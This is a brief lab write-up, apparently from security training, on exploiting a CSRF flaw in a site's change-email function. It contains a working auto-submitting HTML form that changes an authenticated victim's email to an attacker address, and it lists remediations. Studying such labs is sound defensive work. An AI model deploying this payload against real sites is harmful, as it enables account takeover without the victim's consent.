# Lab: CSRF Vulnerability in Change Email Functionality

## 🎯 Objective
Exploit a CSRF vulnerability to change a victim's email address.

## 🔍 Analysis
The application allows users to change their email without requiring any CSRF token or additional verification.

This makes the request vulnerable to cross-site request forgery.

## 💥 Exploitation
I captured the email change request using Burp Suite and generated a CSRF PoC.

The malicious HTML form:

<form action="https://vulnerable-site.com/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@email.com">
</form>

<script>
document.forms[0].submit();
</script>

When the victim visits this page while authenticated, their email gets changed without their consent.

## 🛠 Tools Used
- Burp Suite (Proxy & CSRF PoC Generator)
- Browser

## 🧩 Key Takeaway
Missing CSRF protection allows attackers to perform actions on behalf of authenticated users.

## 🔐 Remediation
- Implement anti-CSRF tokens
- Use SameSite cookies
- Require re-authentication for sensitive actions